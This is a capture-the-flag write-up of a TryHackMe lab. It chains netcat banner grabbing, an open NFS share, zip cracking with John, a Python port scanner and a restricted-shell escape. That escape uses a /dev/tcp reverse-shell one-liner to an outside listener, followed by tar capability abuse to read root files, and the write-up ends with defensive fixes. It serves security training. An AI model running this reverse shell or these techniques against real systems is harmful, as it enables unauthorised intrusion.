# The Server From Hell — TryHackMe (Medium)

**Techniques:** Port-knocking-style hint chain, NFS misconfiguration,
ZIP password cracking, custom SSH port discovery, restricted shell
escape, `cap_dac_read_search` abuse via `tar`

## Overview

A puzzle box that deliberately skips the usual nmap-first approach: the
room itself tells you to start on port 1337, which hands out clues one
at a time instead of a normal attack surface. Following the trail leads
through a misconfigured NFS share, a crackable zip backup containing an
SSH key, a non-standard SSH port found by brute-force scanning, a
restricted shell that needs escaping, and finally a Linux capability on
`tar` that reads any file as root.

## Starting Point: Port 1337

```bash
nc -nv 10.113.170.186 1337
```

```
Welcome traveller, to the beginning of your journey
To begin, find the trollface
Legend says he's hiding in the first 100 ports
Try printing the banners from the ports
```

A quick script grabs the banner from every port in that range:

```bash
for port in {1..100}; do echo -n "Port: $port -> "; nc -w 2 10.113.170.186 $port; echo; done
```

![Banner grab revealing the next hint](images/banner-grab-hint.png)

One of the banners points to port 12345.

## Port 12345: NFS Hint

```bash
nc 10.113.170.186 12345
```

```
NFS shares are cool, especially when they are misconfigured
It's on the standard port, no need for another scan
```

```bash
showmount -e 10.113.170.186
```

```
Export list for 10.113.170.186:
/home/nfs *
```

Exported to everyone, no host restriction.

```bash
sudo mkdir /mnt/room
sudo mount -t nfs -o nolock 10.113.170.186:/home/nfs /mnt/room/
ls /mnt/room
```

```
backup.zip
```

## Cracking the Backup

```bash
cp /mnt/room/backup.zip ~/hell/
zip2john backup.zip > back
john back -w ~/Downloads/rockyou.txt
```

![Password cracked with John](images/john-zip-crack.png)

```
[REDACTED]
```

```bash
unzip backup.zip
cd home/hades/.ssh/
ls
```

```
authorized_keys  flag.txt  hint.txt  id_rsa  id_rsa.pub
```

## First Flag

```bash
cat flag.txt
```

```
thm{[REDACTED]}
```

```bash
cat hint.txt
```

```
2500-4500
```

The hint plus a private key sitting right there is a clear signal: SSH is
running on a non-standard port somewhere in that range.

## Finding SSH in the Port Range

A quick threaded Python scanner checks every port for an SSH banner:

```python
import socket
from concurrent.futures import ThreadPoolExecutor, as_completed

TARGET = "<target_ip>"
START_PORT, END_PORT = 2500, 4500
TIMEOUT = 0.2
THREADS = 300

def check_ssh(port):
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(TIMEOUT)
            s.connect((TARGET, port))
            banner = s.recv(1024).decode(errors="ignore")
            if "SSH" in banner:
                return f"[+] SSH FOUND on port {port} | {banner.strip()}"
    except:
        return None

with ThreadPoolExecutor(max_workers=THREADS) as executor:
    futures = [executor.submit(check_ssh, p) for p in range(START_PORT, END_PORT + 1)]
    for future in as_completed(futures):
        result = future.result()
        if result:
            print(result)
```

![SSH found on port 3333](images/ssh-port-found.png)

## Initial Access and Shell Escape

```bash
ssh hades@10.113.170.186 -p3333 -i id_rsa
```

The login drops into a restricted Ruby shell rather than bash. Ruby's
`system` call breaks out of that restriction directly:

```ruby
system("bash", "-c", "bash -i >& /dev/tcp/192.168.133.45/4444 0>&1")
```

```bash
nc -lvnp 4444
```

![Reverse shell after escaping the restricted shell](images/shell-escape.png)

**Why this works:** a restricted shell only controls what commands the
shell itself exposes, it doesn't stop an embedded interpreter like Ruby
from calling out to the OS directly once you have any code execution at
all inside it.

## User Flag

```
thm{[REDACTED]}
```

## Privilege Escalation: `tar` Capability Abuse

```bash
getcap -r / 2>/dev/null
```

```
/usr/bin/mtr-packet = cap_net_raw+ep
/bin/tar = cap_dac_read_search+ep
```

`cap_dac_read_search` lets a binary bypass file read permission checks
entirely. GTFOBins documents a `tar` technique for exactly this capability,
letting it read any file on the system regardless of ownership:

![Reading the root flag via tar capability abuse](images/tar-cap-root.png)

```
thm{[REDACTED]}
```

## Fix It

- World-exported NFS shares (`*`) hand data to anyone on the network.
  Restrict exports to specific hosts, and never leave credential material
  (SSH keys) on a share at all.
- Weak zip passwords are crackable in seconds with a common wordlist. Use
  strong, randomly generated passwords for anything containing secrets.
- Restricted/"rbash"-style shells are not a real security boundary once
  any interpreter with shell-out capability is reachable from inside them.
  Don't rely on a restricted shell as the only control on an account.
- Audit binary capabilities (`getcap -r / 2>/dev/null`) regularly.
  `cap_dac_read_search` on a general-purpose tool like `tar` is equivalent
  to arbitrary file read as root.
